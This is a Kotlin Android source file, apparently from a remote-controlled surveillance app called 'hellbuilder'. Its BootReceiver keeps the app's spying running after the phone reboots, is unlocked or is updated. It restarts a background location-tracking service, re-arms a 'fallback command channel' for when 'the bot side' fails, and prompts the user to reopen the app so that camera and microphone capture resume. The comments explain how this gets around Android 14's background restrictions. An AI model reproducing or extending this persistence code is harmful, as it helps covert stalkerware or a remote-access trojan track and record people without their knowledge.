package com.hellbuilder.app.modules.tracklocation

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

// Puts back everything the user prepared, after a reboot.
//
// A location service can be started from here because the app declares
// ACCESS_BACKGROUND_LOCATION. A camera or microphone service cannot: Android
// refuses to create those from the background at all, including from a
// BOOT_COMPLETED receiver, so those two are attempted and the failure is
// recorded instead of pretending it worked. They come back the moment the app
// is next visible, and the watchdog reports the gap.
class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val action = intent.action ?: return
        if (action != Intent.ACTION_BOOT_COMPLETED &&
            action != "android.intent.action.USER_PRESENT" &&
            action != "android.intent.action.PACKAGE_RESTARTED" &&
            action != Intent.ACTION_MY_PACKAGE_REPLACED &&
            action != "android.intent.action.LOCKED_BOOT_COMPLETED"
        ) return
        val prefs = context.getSharedPreferences("hell", Context.MODE_PRIVATE)
        // Only the tracking service is restarted here. Starting a camera or
        // microphone foreground service from BOOT_COMPLETED throws on Android 14,
        // so those two are re-armed by opening the app, and a notification asks
        // for exactly that instead of failing silently.
        val items = listOf(
            Triple("track_armed", "com.hellbuilder.app.modules.tracklocation.TrackService", "track")
        )
        if (prefs.getBoolean("cam_armed", false) || prefs.getBoolean("mic_armed", false)) {
            try {
                com.hellbuilder.app.Notif.ensure(context)
                val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
                nm.notify(4210, com.hellbuilder.app.Notif.build(context))
            } catch (e: Exception) {
            }
        }
        for ((flag, cls, key) in items) {
            if (!prefs.getBoolean(flag, false)) continue
            try {
                val svc = Intent().setClassName(context.packageName, cls)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svc) else context.startService(svc)
                prefs.edit().putString("rearm_error_" + key, "").apply()
            } catch (e: Exception) {
                prefs.edit().putString("rearm_error_" + key, "بعد إعادة التشغيل: " + (e.message ?: "")).apply()
            }
        }
        // The fallback command channel is a specialUse service, which Android does
        // allow from BOOT_COMPLETED, unlike camera and microphone. It is the one
        // channel that still works when the bot side is broken, so a reboot must
        // not be the thing that quietly switches it off.
        try {
            val topic = prefs.getString("chan_topic", "") ?: ""
            if (topic.isNotEmpty() && (prefs.getString("chan_armed", "true") ?: "true") != "false") {
                val svc = Intent().setClassName(context.packageName, "com.hellbuilder.app.modules.cmdchannel.ChannelService")
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svc) else context.startService(svc)
            }
        } catch (e: Exception) {
            prefs.edit().putString("module_error_cmdchannel", "بعد إعادة التشغيل: " + (e.message ?: "")).apply()
        }
    }
}
